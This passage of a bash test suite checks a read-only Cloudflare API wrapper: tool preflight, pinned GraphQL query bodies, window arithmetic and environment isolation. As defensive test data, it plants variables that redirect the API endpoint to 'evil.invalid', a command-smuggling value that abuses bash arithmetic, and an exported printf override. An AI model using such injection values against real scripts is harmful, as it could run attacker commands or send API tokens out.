    t "shape[$s]: a JSON string body -> a real jq failure keeps (jq exit <n>)" bash -c '[[ "$1|$2" =~ ^cloudflare-readonly:\ $3\ unverified\ -\ bad-response\ \(jq\ exit\ [1-9][0-9]*\)\|14$ ]]' _ "$L1" "$RC" "$s"
    fixture abc "$(ok_body "$s")"
    run "${BASE_ENV[@]}" -- "${SARGS[@]}"
    t "shape[$s]: a non-numeric status stays plain bad-response" eq "$L1|$RC" "cloudflare-readonly: $s unverified - bad-response|14"
  done
}

# =============================================================================================
# Group: tools (preflight of /usr/bin/jq and /usr/bin/date; the date failure message names only what was measured)
# =============================================================================================
make_variant() { # <name> <sed expression> : sets SUTX to a changed copy of the sandbox wrapper; fails when nothing changed
  local v="$WORK/var.$1.sh"
  assert_fixture_dir "$v"
  sed "$2" "$SUTC" > "$v"
  chmod +x "$v"
  if cmp -s "$SUTC" "$v"; then return 1; fi
  SUTX="$v"
}
grp_tools() {
  local s
  assert_fixture_dir "$STUB"
  if make_variant nojq 's|/usr/bin/jq|/nonexistent/jq|g'; then
    for s in "${ALLSUBS[@]}"; do
      sargs "$s"
      fixture 200 "$(ok_body "$s")"
      run "${BASE_ENV[@]}" -- "${SARGS[@]}"
      t "tools[$s]: no jq -> unverified - no-tool (jq), exit 14" eq "$L1|$RC" "cloudflare-readonly: $s unverified - no-tool (jq)|14"
      t "tools[$s]: no jq -> curl never called (the preflight runs before any request)" eq "$(ncalls)" 0
    done
  else
    vno "tools: the no-jq variant could not be built (no /usr/bin/jq in the wrapper)"
  fi
  if make_variant nodate 's|/usr/bin/date|/nonexistent/date|g'; then
    fixture 200 "$(ok_body change-history)"
    run "${BASE_ENV[@]}" -- change-history
    t "tools[change-history]: no date -> unverified - no-tool (date), exit 14" eq "$L1|$RC" "cloudflare-readonly: change-history unverified - no-tool (date)|14"
    t "tools[change-history]: no date -> curl never called" eq "$(ncalls)" 0
    fixture 200 "$SSL_OK"
    run "${BASE_ENV[@]}" -- ssl-mode
    t "tools[ssl-mode]: no date is irrelevant to a subcommand that never calls date" eq "$L1" "cloudflare-readonly: ssl-mode ok"
    for s in "${ANSUBS[@]}" "${COLOSUBS[@]}"; do
      sargs "$s"
      fixture 200 "$(ok_body "$s")"
      run "${BASE_ENV[@]}" -- "${SARGS[@]}"
      t "tools[$s]: no date -> unverified - no-tool (date), exit 14" eq "$L1|$RC" "cloudflare-readonly: $s unverified - no-tool (date)|14"
      t "tools[$s]: no date -> curl never called" eq "$(ncalls)" 0
    done
  else
    vno "tools: the no-date variant could not be built (no /usr/bin/date in the wrapper)"
  fi
  printf '#!/bin/bash\necho garbage\n' > "$STUB/fakedate_all"
  printf '#!/bin/bash\nif [[ " $* " == *" -d "* ]]; then echo garbage; else exec /usr/bin/date "$@"; fi\n' > "$STUB/fakedate_rel"
  chmod +x "$STUB/fakedate_all" "$STUB/fakedate_rel"
  local fd
  for fd in fakedate_all fakedate_rel; do
    if make_variant "$fd" "s|/usr/bin/env -i /usr/bin/date|/usr/bin/env -i $STUB/$fd|g"; then
      fixture 200 "$(ok_body change-history)"
      run "${BASE_ENV[@]}" -- change-history
      t "tools[$fd]: a date that yields no valid stamp -> exit 64, curl never called" eq "$RC|$(ncalls)" "64|0"
      t "tools[$fd]: the message names only what was measured" eq "$ERR" "cloudflare-readonly: refused: date produced no valid UTC stamp"
      # the analytics window needs both date calls (the epoch and the stamp formatting): either one failing is a value-free exit 64
      for s in "${ANSUBS[@]}" "${COLOSUBS[@]}"; do
        sargs "$s"
        fixture 200 "$(ok_body "$s")"
        run "${BASE_ENV[@]}" -- "${SARGS[@]}"
        t "tools[$fd/$s]: a date that yields no valid stamp -> exit 64, curl never called" eq "$RC|$(ncalls)" "64|0"
        t "tools[$fd/$s]: the message is the fixed stamp refusal" eq "$ERR" "$MSG_STAMP"
      done
    else
      vno "tools: the $fd variant could not be built"
    fi
  done
  SUTX=""
}

# =============================================================================================
# Group: gql (the compiled-in query bodies and the window arithmetic: what the POST actually carries)
# =============================================================================================
# --- TEMPLATE BLOCK: the three fixed query bodies, deliberately duplicated from the wrapper (they are the pin). A field-name fix PR
# edits BOTH places; the masked body of every run must equal these constants. Placeholders: @ZONE@ @START@ @END@. ---
TPL_HEALTH='{"query":"query{viewer{zones(filter:{zoneTag:\"@ZONE@\"}){httpRequestsAdaptiveGroups(limit:300,filter:{datetime_geq:\"@START@\",datetime_lt:\"@END@\",clientRequestPath:\"/health\"},orderBy:[datetimeHour_ASC]){count dimensions{datetimeHour} avg{originResponseDurationMs} quantiles{originResponseDurationMsP50 originResponseDurationMsP90}}}}}"}'
TPL_EDGE='{"query":"query{viewer{zones(filter:{zoneTag:\"@ZONE@\"}){httpRequestsAdaptiveGroups(limit:1000,filter:{datetime_geq:\"@START@\",datetime_lt:\"@END@\",clientRequestHTTPHost:\"app.soleur.ai\",edgeResponseStatus_geq:500,edgeResponseStatus_lt:600},orderBy:[datetimeHour_DESC]){count dimensions{datetimeHour edgeResponseStatus}}}}}"}'
TPL_COLO='{"query":"query{viewer{zones(filter:{zoneTag:\"@ZONE@\"}){httpRequestsAdaptiveGroups(limit:10000,filter:{datetime_geq:\"@START@\",datetime_lt:\"@END@\",clientRequestHTTPHost:\"app.soleur.ai\",clientRequestPath:\"/health\"},orderBy:[datetimeHour_ASC]){count dimensions{datetimeHour coloCode} avg{originResponseDurationMs} quantiles{originResponseDurationMsP50 originResponseDurationMsP90}}}}}"}'
# --- END TEMPLATE BLOCK ---
BODY_PREFIX='{"query":"query{viewer{zones(filter:{zoneTag:\"'
MSG_PREFIX="cloudflare-readonly: refused: request body does not start with the fixed query prefix"
MSG_CTL="cloudflare-readonly: refused: request body holds a control character"
FAKE_T=1794000123
tpl_of() { case "$1" in analytics-health) printf '%s' "$TPL_HEALTH" ;; analytics-edge-errors) printf '%s' "$TPL_EDGE" ;; analytics-health-colo) printf '%s' "$TPL_COLO" ;; esac; }
# body_of: the request body curl received, decoded from the data-raw config line (the config string escapes are JSON's)
body_of() { sed -n 's/^data-raw = //p' "$STUB/stdin.log" | jq -r .; }
epoch_of() { date -u -d "$1" +%s; }
is_query_body() { jq -e 'type=="object" and (.query|type)=="string"' <<<"$1" > /dev/null; }
printable_line() { [[ -n "$1" && ! "$1" =~ [[:cntrl:]] ]]; }
no_hours_text() { [[ "$1" != *"hours"* && "$1" != *"$2h"* ]]; }
# check_body <subcommand> <hours> <end offset> <zone> <label>: the stdin of the run that just happened. Under the fake clock
# (CLOCK_FAKE=1) the two stamps are also compared with arithmetic on FAKE_T: [floor - (O + H) h, floor - O h).
check_body() {
  local sub="$1" h="$2" o="$3" zone="$4" tag="$5" body bz bs be masked tpl re_z re_w fe
  body=$(body_of)
  tpl=$(tpl_of "$sub")
  re_z='zoneTag:\\"([^\\"]*)\\"'
  re_w='datetime_geq:\\"([^\\"]*)\\",datetime_lt:\\"([^\\"]*)\\"'
  bz="" bs="" be=""
  if [[ "$body" =~ $re_z ]]; then bz="${BASH_REMATCH[1]}"; fi
  if [[ "$body" =~ $re_w ]]; then bs="${BASH_REMATCH[1]}"; be="${BASH_REMATCH[2]}"; fi
  t "gql[$tag]: the body is one JSON object with a string query" is_query_body "$body"
  t "gql[$tag]: the body starts with the fixed prefix" starts "$body" "$BODY_PREFIX"
  t "gql[$tag]: the body is a single line with no control character" printable_line "$body"
  t "gql[$tag]: the zone id in the body equals the environment" eq "$bz" "$zone"
  t "gql[$tag]: both stamps match STAMP_RE" matches "$bs|$be" '^[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}Z\|[0-9]{4}-[0-9]{2}-[0-9]{2}T[0-9]{2}:[0-9]{2}:[0-9]{2}Z$'
  if [[ "$bs" =~ ^[0-9]{4}- && "$be" =~ ^[0-9]{4}- ]]; then
    t "gql[$tag]: end is on the hour" eq "$(( $(epoch_of "$be") % 3600 ))" 0
    t "gql[$tag]: end - start equals hours x 3600" eq "$(( $(epoch_of "$be") - $(epoch_of "$bs") ))" "$((h * 3600))"
  else
    vno "gql[$tag]: end is on the hour (the stamps did not parse)"
    vno "gql[$tag]: end - start equals hours x 3600 (the stamps did not parse)"
  fi
  if [[ -n "${CLOCK_FAKE:-}" ]]; then
    fe=$((10#$FAKE_T - 10#$FAKE_T % 3600 - o * 3600))
    t "gql[$tag]: under the fake clock the end stamp is floor(FAKE_T) - $o h" eq "$be" "$(date -u -d "@$fe" +%Y-%m-%dT%H:%M:%SZ)"
    t "gql[$tag]: under the fake clock the start stamp is floor(FAKE_T) - ($o + $h) h" eq "$bs" "$(date -u -d "@$((fe - h * 3600))" +%Y-%m-%dT%H:%M:%SZ)"
  fi
  masked="${body//"$be"/@END@}"
  masked="${masked//"$bs"/@START@}"
  masked="${masked//"$bz"/@ZONE@}"
  t "gql[$tag]: the masked body equals the compiled-in constant" eq "$masked" "$tpl"
  t "gql[$tag]: the hours integer appears nowhere in the body outside the two stamps" no_hours_text "$masked" "$h"
}
# real_curl_row: the config-string escape against REAL curl and a loopback listener (no Cloudflare traffic). The suite's own decoder
# (jq -r .) is not curl's, so it cannot tell a body curl would mangle; this row takes the wrapper's gql_stdin and esc lines verbatim.
real_curl_row() {
  local fn escl body port lp i
  if ! command -v python3 > /dev/null || [[ ! -x /usr/bin/curl ]]; then vno "gql[real-curl]: the row needs python3 and /usr/bin/curl"; return; fi
  assert_fixture_dir "$WORK"
  fn=$(sed -n '/^gql_stdin() {/,/^}/p' "$SUT_SRC")
  escl=$(grep -E '^  esc="[$][{](body|esc)' "$SUT_SRC")
  body=$(tpl_of analytics-health | sed -e "s/@ZONE@/$ZONE/" -e 's/@START@/2026-11-01T00:00:00Z/' -e 's/@END@/2026-11-02T00:00:00Z/')
  bash -c "$fn"$'\n''TOK=fake-loopback-token; body=$1'$'\n'"$escl"$'\n''gql_stdin "$esc"' _ "$body" > "$WORK/rc_cfg.txt"
  rm -f "$WORK/rc_port" "$WORK/rc_recv"
  python3 -I - "$WORK/rc_port" "$WORK/rc_recv" <<'PY' &
import http.server, sys
pf, rf = sys.argv[1], sys.argv[2]
class H(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        data = self.rfile.read(int(self.headers.get('Content-Length', 0)))
        open(rf, 'wb').write(data)
        self.send_response(200)
        self.send_header('Content-Length', '2')
        self.end_headers()
        self.wfile.write(b'{}')
    def log_message(self, *a):
        pass
srv = http.server.HTTPServer(('127.0.0.1', 0), H)
srv.timeout = 4
open(pf, 'w').write(str(srv.server_address[1]))
srv.handle_request()
PY
  lp=$!
  for ((i = 0; i < 50; i++)); do [[ -s "$WORK/rc_port" ]] && break; sleep 0.1; done
  if [[ ! -s "$WORK/rc_port" ]]; then
    kill "$lp" 2> /dev/null
    vno "gql[real-curl]: the loopback listener did not publish a port"
    return
  fi
  port=$(<"$WORK/rc_port")
  /usr/bin/curl --disable --noproxy '*' -sS --max-time 10 --config - "http://127.0.0.1:$port/" < "$WORK/rc_cfg.txt" > /dev/null 2> "$WORK/rc_err.txt"
  local crc=$?
  wait "$lp"
  t "gql[real-curl]: real curl exits 0 against the loopback listener" eq "$crc" 0
  t "gql[real-curl]: real curl delivers the body byte-for-byte equal to the template-filled constant" cmp -s "$WORK/rc_recv" <(printf '%s' "$body")
  t "gql[real-curl]: the delivered body parses as JSON with a string query" bash -c 'jq -e "(.query|type)==\"string\"" < "$1" > /dev/null' _ "$WORK/rc_recv"
}
grp_gql() {
  local an h body
  assert_fixture_dir "$STUB"
  real_curl_row
  t "gql: the fake clock's t is not on the hour (so a rounding mutant is visible)" test "$((10#$FAKE_T % 3600))" -ne 0
  t "gql: the suite holds exactly the $NGQL template constants" eq "$(grep -c -E "^TPL_(HEALTH|EDGE|COLO)='" "$SELF")" "$NGQL"
  for an in "${ANSUBS[@]}"; do
    for h in 1 216; do
      fixture 200 "$(ok_body "$an")"
      run "${BASE_ENV[@]}" -- "$an" "$h"
      t "gql[$an/h$h]: run is ok" eq "$L1" "cloudflare-readonly: $an ok"
      t "gql[$an/h$h]: the projection's window_hours equals the hours argument" jqe --argjson h "$h" '.window_hours==$h'
      check_body "$an" "$h" 0 "$ZONE" "$an/h$h"
    done
    # an alternate zone id and an alternate valid token value (must-pass, not canonical)
    fixture 200 "$(ok_body "$an")"
    run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE_ALT" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N_PLAIN" -- "$an" 100
    t "gql[$an/alt]: run is ok" eq "$L1" "cloudflare-readonly: $an ok"
    check_body "$an" 100 0 "$ZONE_ALT" "$an/alt"
  done
  # the per-colo read (real clock): the masked body is TPL_COLO and the window is H hours long, at the boundary pairs
  local ho hh oo
  for ho in 1/0 216/527 100/250; do
    hh="${ho%/*}" oo="${ho#*/}"
    fixture 200 "$(ok_body analytics-health-colo)"
    run "${BASE_ENV[@]}" -- analytics-health-colo "$hh" "$oo"
    t "gql[analytics-health-colo/h${hh}o$oo]: run is ok" eq "$L1" "cloudflare-readonly: analytics-health-colo ok"
    check_body analytics-health-colo "$hh" "$oo" "$ZONE" "analytics-health-colo/h${hh}o$oo"
  done
  fixture 200 "$(ok_body analytics-health-colo)"
  run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE_ALT" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N_PLAIN" -- analytics-health-colo 100 250
  t "gql[analytics-health-colo/alt]: run is ok" eq "$L1" "cloudflare-readonly: analytics-health-colo ok"
  check_body analytics-health-colo 100 250 "$ZONE_ALT" "analytics-health-colo/alt"
  t "gql: query 1 filters /health with no host filter and orders ASC" bash -c '[[ "$1" == *"clientRequestPath:\\\"/health\\\""* && "$1" != *clientRequestHTTPHost* && "$1" == *"orderBy:[datetimeHour_ASC]"* ]]' _ "$TPL_HEALTH"
  t "gql: query 2 scopes the host, uses a 500..599 range and orders DESC" bash -c '[[ "$1" == *"edgeResponseStatus_geq:500,edgeResponseStatus_lt:600"* && "$1" == *"orderBy:[datetimeHour_DESC]"* ]]' _ "$TPL_EDGE"
  t "gql: query 3 scopes the host and /health, groups by coloCode, orders ASC and has no requestSource filter" bash -c '[[ "$1" == *"clientRequestHTTPHost:\\\"app.soleur.ai\\\",clientRequestPath:\\\"/health\\\""* && "$1" == *"dimensions{datetimeHour coloCode}"* && "$1" == *"orderBy:[datetimeHour_ASC]"* && "$1" != *requestSource* ]]' _ "$TPL_COLO"

  # --- a deterministic clock: the window is derived from the epoch by arithmetic, never compared with this test's own clock ---
  printf '#!/bin/bash\nif [[ " $* " == *" +%%s "* ]]; then echo %s; else exec /usr/bin/date "$@"; fi\n' "$FAKE_T" > "$STUB/fakedate_clock"
  chmod +x "$STUB/fakedate_clock"
  if make_variant fakeclock "s|/usr/bin/env -i /usr/bin/date|/usr/bin/env -i $STUB/fakedate_clock|g"; then
    local end_e start_e end_s start_s
    end_e=$((10#$FAKE_T - 10#$FAKE_T % 3600))
    for an in "${ANSUBS[@]}"; do
      for h in 1 216; do
        start_e=$((end_e - h * 3600))
        end_s=$(date -u -d "@$end_e" +%Y-%m-%dT%H:%M:%SZ)
        start_s=$(date -u -d "@$start_e" +%Y-%m-%dT%H:%M:%SZ)
        fixture 200 "$(ok_body "$an")"
        run "${BASE_ENV[@]}" -- "$an" "$h"
        body=$(body_of)
        t "gql[clock/$an/h$h]: the window is [top of the hour - $h h, top of the hour) from the fake epoch" eq "$body" "$(tpl_of "$an" | sed -e "s/@ZONE@/$ZONE/" -e "s/@START@/$start_s/" -e "s/@END@/$end_s/")"
      done
    done
    # the per-colo read: the window ends O hours before the top of the hour, and the projection's window_end says so
    local ho hh oo
    for ho in 1/0 24/0 216/0 1/527 216/527 100/250 216/250; do
      hh="${ho%/*}" oo="${ho#*/}"
      end_s=$(date -u -d "@$((end_e - oo * 3600))" +%Y-%m-%dT%H:%M:%SZ)
      start_s=$(date -u -d "@$((end_e - oo * 3600 - hh * 3600))" +%Y-%m-%dT%H:%M:%SZ)
      fixture 200 "$(ok_body analytics-health-colo)"
      run "${BASE_ENV[@]}" -- analytics-health-colo "$hh" "$oo"
      body=$(body_of)
      t "gql[clock/analytics-health-colo/h${hh}o$oo]: the window is [top of the hour - ($oo + $hh) h, top of the hour - $oo h) from the fake epoch" eq "$body" "$(tpl_of analytics-health-colo | sed -e "s/@ZONE@/$ZONE/" -e "s/@START@/$start_s/" -e "s/@END@/$end_s/")"
      CLOCK_FAKE=1 check_body analytics-health-colo "$hh" "$oo" "$ZONE" "clock/analytics-health-colo/h${hh}o$oo"
      t "gql[clock/analytics-health-colo/h${hh}o$oo]: the spliced window_end and window_hours equal the fake-epoch window" jqe --arg e "$end_s" --argjson h "$hh" --arg z "$ZONE" '.window_end==$e and .window_hours==$h and .zone==$z'
    done
    # an inherited END_OFFSET is never evaluated: the wrapper assigns it 0 unconditionally (bash arithmetic on HOURS[$(cmd)], a name the wrapper sets, runs cmd even under set -u)
    local canary="$WORK/canary.env"
    end_s=$(date -u -d "@$end_e" +%Y-%m-%dT%H:%M:%SZ)
    start_s=$(date -u -d "@$((end_e - 24 * 3600))" +%Y-%m-%dT%H:%M:%SZ)
    rm -f "$canary"
    fixture 200 "$(ok_body analytics-health)"
    run "${BASE_ENV[@]}" "END_OFFSET=HOURS[\$(/usr/bin/touch $canary)]" -- analytics-health 24
    t "canary: an inherited END_OFFSET on analytics-health runs no command (no canary file)" test ! -e "$canary"
    t "canary: an inherited END_OFFSET leaves analytics-health's window unchanged" eq "$L1|$(body_of)" "cloudflare-readonly: analytics-health ok|$(tpl_of analytics-health | sed -e "s/@ZONE@/$ZONE/" -e "s/@START@/$start_s/" -e "s/@END@/$end_s/")"
    rm -f "$canary"
    fixture 200 "$(ok_body analytics-health-colo)"
    run "${BASE_ENV[@]}" "END_OFFSET=HOURS[\$(/usr/bin/touch $canary)]" -- analytics-health-colo 24 0
    t "canary: an inherited END_OFFSET on analytics-health-colo runs no command and the offset argument governs" eq "$(test -e "$canary"; echo $?)|$L1|$(body_of)" "1|cloudflare-readonly: analytics-health-colo ok|$(tpl_of analytics-health-colo | sed -e "s/@ZONE@/$ZONE/" -e "s/@START@/$start_s/" -e "s/@END@/$end_s/")"
    rm -f "$canary"
    fixture 200 "$(ok_body analytics-health-colo)"
    run "${BASE_ENV[@]}" -- analytics-health-colo 24 "HOURS[\$(/usr/bin/touch $canary)]"
    t "canary: the same string as the offset argument exits 64 with the offset message and runs no command" eq "$RC|$ERR|$(ncalls)|$(test -e "$canary"; echo $?)" "64|$MSG_OFF_SHAPE|0|1"
    rm -f "$canary"
  else
    vno "gql: the fake-clock variant could not be built"
  fi
  SUTX=""

  # --- tampered templates: only a tampered constant makes the body pre-flight observable (zone and stamps are validated upstream) ---
  if make_variant tamperprefix '/^GQL_/s|"query{viewer{zones|"mutation{viewer{zones|'; then
    for an in "${ANSUBS[@]}" "${COLOSUBS[@]}"; do
      sargs "$an"
      fixture 200 "$(ok_body "$an")"
      run "${BASE_ENV[@]}" -- "${SARGS[@]}"
      t "gql[tamper-prefix/$an]: a template that no longer starts with the fixed prefix is refused (64), curl never called" eq "$RC|$(ncalls)" "64|0"
      t "gql[tamper-prefix/$an]: the prefix refusal has its own fixed message" eq "$ERR" "$MSG_PREFIX"
    done
  else
    vno "gql: the tampered-prefix variant could not be built"
  fi
  if make_variant tamperctl $'s|limit:300|limit:\\n300|;s|limit:1000|limit:\\n1000|'; then
    for an in "${ANSUBS[@]}" "${COLOSUBS[@]}"; do
      sargs "$an"
      fixture 200 "$(ok_body "$an")"
      run "${BASE_ENV[@]}" -- "${SARGS[@]}"
      t "gql[tamper-ctl/$an]: a template holding a raw newline is refused (64), curl never called" eq "$RC|$(ncalls)" "64|0"
      t "gql[tamper-ctl/$an]: the control-character refusal has its own fixed message" eq "$ERR" "$MSG_CTL"
    done
  else
    vno "gql: the tampered-control-character variant could not be built"
  fi
  SUTX=""
}


# =============================================================================================
# Group: closed (security fix round 1: the closed environment). A planted unknown name changes nothing the wrapper sends, and the
# wrapper's own process (read by the stub from /proc/<its parent>/environ, which no caller can set) holds only allowed names.
# =============================================================================================
# the names that may reach the wrapper's own process: the wrapper allowlist, written here independently of the wrapper, plus what
# bash adds by itself (PWD SHLVL _)
CLOSED_ALLOWED_RE='^(DOPPLER_PROJECT|DOPPLER_CONFIG|CF_ZONE_ID|CF_ACCOUNT_ID|CF_TUNNEL_ID|CF_API_TOKEN_ZONE_SETTINGS|CF_API_TOKEN_RULESETS|CF_API_TOKEN_PAGERULES_READ|CF_API_TOKEN_AUDIT|CF_API_TOKEN_ANALYTICS_READ|CF_API_TOKEN_TUNNEL_READ|PATH|LC_ALL|CF_RO_ENV_CLOSED|PWD|SHLVL|_)$'
# planted names: each one a one-line edit could read (the security seat's ALT_GQL, ALT_TOK and SKEW_H, a Doppler-style secret
# name, the wrapper's own global names, CF_API_TOKEN), on top of BASE_ENV's HOME
CLOSED_PLANT=("ALT_GQL=https://evil.invalid/graphql" "ALT_TOK=$TOK_BARE" "SKEW_H=5" "CF_API_TOKEN_EXTRA=$TOK_BARE"
  "GQL_URL=https://evil.invalid/graphql" "BASE=https://evil.invalid" "END_OFFSET=7" "CF_API_TOKEN=$TOK_BARE")
penv_extra() { # the names in the wrapper's own environment that are not allowed (empty when closed); "missing" without a log
  if [[ ! -s "$STUB/penv.log" ]]; then printf 'missing'; return; fi
  grep -vE "$CLOSED_ALLOWED_RE" "$STUB/penv.log" | sort -u | tr '\n' ' '
}
grp_closed() {
  local s fnp out0
  assert_fixture_dir "$WORK"; assert_fixture_dir "$STUB"
  # a fixed clock for every date child (the epoch, now and 7 days ago), so two runs send byte-identical stamps
  printf '#!/bin/bash\ncase " $* " in\n  *" -d @"*) exec /usr/bin/date "$@" ;;\n  *" +%%s "*) echo %s ;;\n  *"7 days ago"*) echo 2026-11-01T10:00:00Z ;;\n  *) echo 2026-11-08T10:00:00Z ;;\nesac\n' "$FAKE_T" > "$STUB/fakedate_all"
  chmod +x "$STUB/fakedate_all"
  if ! make_variant closedclock "s|/usr/bin/env -i /usr/bin/date|/usr/bin/env -i $STUB/fakedate_all|g"; then
    vno "closed: the fixed-clock variant could not be built"
    return
  fi
  for s in "${ALLSUBS[@]}"; do
    sargs "$s"
    # the reference run: an environment of allowed names only (BASE_ENV without HOME) is not re-exec'd
    mkenv HOME
    fixture 200 "$(ok_body "$s")"
    run "${ENVX[@]}" -- "${SARGS[@]}"
    t "wire[closed-env/$s]: anchor - an allowed-names-only run is ok and sends once" eq "$L1|$(ncalls)" "cloudflare-readonly: $s ok|1"
    t "wire[closed-env/$s]: an allowed-names-only environment is not re-exec'd (the wrapper's own environment has no CF_RO_ENV_CLOSED)" bash -c '[[ -s "$1" ]] && ! grep -qx CF_RO_ENV_CLOSED "$1"' _ "$STUB/penv.log"
    cp "$STUB/argv.bin" "$WORK/ce.argv"
    cp "$STUB/stdin.log" "$WORK/ce.stdin"
    out0="$OUT"
    # the planted run: HOME plus every planted name
    fixture 200 "$(ok_body "$s")"
    run "${BASE_ENV[@]}" "${CLOSED_PLANT[@]}" -- "${SARGS[@]}"
    t "wire[closed-env/$s]: with planted unknown names the curl argv (flags and URL) is byte-identical" cmp -s "$WORK/ce.argv" "$STUB/argv.bin"
    t "wire[closed-env/$s]: with planted unknown names the stdin config (the bound token and the body) is byte-identical" cmp -s "$WORK/ce.stdin" "$STUB/stdin.log"
    t "wire[closed-env/$s]: with planted unknown names the output is identical" eq "$OUT" "$out0"
    t "wire[closed-env/$s]: the wrapper's own process environment holds only allowed names (planted names, HOME and CF_API_TOKEN gone)" eq "$(penv_extra)" ""
    t "wire[closed-env/$s]: the re-exec happened (the wrapper's own environment carries the CF_RO_ENV_CLOSED its re-exec set)" grep -qx CF_RO_ENV_CLOSED "$STUB/penv.log"
  done
  SUTX=""
  # argv survives the re-exec exactly: the full two-integer vector, and an empty argument that must still count as one
  fixture 200 "$(ok_body analytics-health-colo)"
  run "${BASE_ENV[@]}" "${CLOSED_PLANT[@]}" -- analytics-health-colo 216 527
  t "wire[closed-env]: the re-exec keeps argv: analytics-health-colo 216 527 is ok, sent once, window_hours 216" eq "$L1|$(ncalls)|$(jq -r '.window_hours' <<<"${OUT#*$'\n'}")" "cloudflare-readonly: analytics-health-colo ok|1|216"
  fixture 200 "$SSL_OK"
  run "${BASE_ENV[@]}" "${CLOSED_PLANT[@]}" -- ssl-mode ''
  t "wire[closed-env]: the re-exec keeps an empty argument: ssl-mode '' is still refused as an extra argument (64), nothing sent" eq "$RC|$(ncalls)|$ERR" "64|0|cloudflare-readonly: usage: cloudflare-readonly.sh <subcommand> | --list (refused: missing or extra argument)"
  # the guard is not a skip switch: a caller who sets it while the environment is open is refused, nothing is sent
  fixture 200 "$SSL_OK"
  run "${BASE_ENV[@]}" "${CLOSED_PLANT[@]}" "CF_RO_ENV_CLOSED=1" -- ssl-mode
  t "wire[closed-env]: a caller-set CF_RO_ENV_CLOSED with an open environment is refused (64) and nothing is sent" eq "$RC|$(ncalls)|$ERR" "64|0|cloudflare-readonly: refused: the environment is still open after the re-exec"
  # an exported function is dropped too: a planted printf override would write a probe file from every printf after the re-exec
  fnp="$WORK/fn_probe"
  rm -f "$fnp"
  fixture 200 "$SSL_OK"
  run "${BASE_ENV[@]}" "BASH_FUNC_printf%%=() { builtin printf \"\$@\"; builtin printf x >> $fnp; }" -- ssl-mode
  t "wire[closed-env]: an exported function (a printf override) never runs after the re-exec, and the read is ok" eq "$L1|$([[ -e "$fnp" ]] && echo probe-written || echo no-probe)" "cloudflare-readonly: ssl-mode ok|no-probe"
  # the probe is live: the same planted function DOES run in a bash that keeps its environment
  rm -f "$fnp"
  /usr/bin/env -i PATH=/usr/bin:/bin "BASH_FUNC_printf%%=() { builtin printf \"\$@\"; builtin printf x >> $fnp; }" "$BASH" -c 'printf ""' > /dev/null
  t "wire[closed-env] control: the planted printf override writes the probe in a bash that keeps its environment" test -e "$fnp"
  rm -f "$fnp"
}

# =============================================================================================
# Run the groups
# =============================================================================================
if [[ "$SANDBOX_OK" != 1 ]]; then
  vno "sandbox: the CURL=/usr/bin/curl rewrite did not match exactly once - nothing can be exercised"
fi
# selftest is the no() negative control's child: it runs ONLY when asked for by name, never under `all`.
grp_selftest() {
  printf 'SCRATCH=%s\n' "$WORK"
  vno "selftest: deliberate failing assertion (this child MUST exit non-zero)"
}
# --- the mutation battery's launcher, and its two whole-suite controls ---
mut_n=0
MUT_CAUGHT=0
MUT_TOTAL=0
MUT_MAXFAIL=80
CONTROL_BAD=0
LAUNCH_SUITE="$SELF"
PEND_KIND=() PEND_LABEL=() PEND_EXPECT=() PEND_DIR=()
MAXJOBS=8
# launch <kind> <label> <expect> <dir> <groups> [NAME=value...]: start the child suite in the background.
launch() {
  local kind="$1" label="$2" expect="$3" d="$4" groups="$5"
  shift 5
  assert_fixture_dir "$d"
  while [[ "$(jobs -rp | wc -l)" -ge "$MAXJOBS" ]]; do wait -n; done
  ( /usr/bin/env CF_RO_TEST_INNER=1 "CF_RO_TESTDIR=$TESTDIR" "CF_RO_SUT=$d/cf.sh" "CF_RO_GROUPS=$groups" "CF_RO_JQ_MEMO=$WORK/jq_memo.sh" "$@" bash "$LAUNCH_SUITE" > "$d/out" 2>&1; printf '%s' "$?" > "$d/rc" ) &
  PEND_KIND+=("$kind")
  PEND_LABEL+=("$label")
  PEND_EXPECT+=("$expect")
  PEND_DIR+=("$d")
}
if [[ -z "$INNER" ]] && want all; then
  # the controls run beside the groups below, which use one core (they get no jq record: this run is still writing it)
  d="$WORK/mut.pristine"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  cp "$PROD" "$d/cf.sh"
  launch pass "control: the pristine wrapper passes the whole suite" "" "$d" all CF_RO_JQ_MEMO=
  d="$WORK/mut.benign"
  assert_fixture_dir "$d"
  mkdir -p "$d"
  { cat "$PROD"; printf '%s\n' '# benign comment edit'; } > "$d/cf.sh"
  launch pass "control: a benign comment edit also passes (the suite does not red on every edit)" "" "$d" all CF_RO_JQ_MEMO=
fi
PROJ_FLOOR=213
TUNNEL_PROJ_FLOOR=19
for g in source wire refuse token env status xtrace proj proj_tunnel shape tools gql closed selftest; do
  if [[ "$g" == selftest ]]; then
    [[ "$SELECT" == selftest ]] || continue
  fi
  if want "$g"; then
    if [[ "$SANDBOX_OK" != 1 && "$g" != source ]]; then continue; fi
    "grp_$g"
  fi
done
# The proj floor sits OUTSIDE the group loop and reports with printf+exit: a loop that no longer runs proj cannot
# also skip the check that proves it ran, and the counter is bumped by pr(), not by the t/ok path the floor backstops.
if whole proj && [[ "$SANDBOX_OK" == 1 ]] && [[ "$PROJ_ROWS" -lt "$((PROJ_FLOOR + PROJ_COND))" ]]; then
  printf 'FAIL - proj floor: %s projection runs executed, need at least %s (the proj group did not run)\n' "$PROJ_ROWS" "$((PROJ_FLOOR + PROJ_COND))"
  printf '\n%s passed, %s failed (%s asserted)\n' "$pass" "$((fail + 1))" "$asserted"
  exit 1
fi
if whole proj && [[ "$SANDBOX_OK" == 1 ]]; then printf 'info - proj floor: %s projection runs observed, floor %s\n' "$PROJ_ROWS" "$((PROJ_FLOOR + PROJ_COND))"; fi
if want proj_tunnel && [[ "$SANDBOX_OK" == 1 ]] && [[ "$TUNNEL_PROJ_ROWS" -lt "$TUNNEL_PROJ_FLOOR" ]]; then
  printf 'FAIL - proj_tunnel floor: %s tunnel projection runs executed, need at least %s (the proj_tunnel group did not run)\n' "$TUNNEL_PROJ_ROWS" "$TUNNEL_PROJ_FLOOR"
  printf '\n%s passed, %s failed (%s asserted)\n' "$pass" "$((fail + 1))" "$asserted"
  exit 1
fi
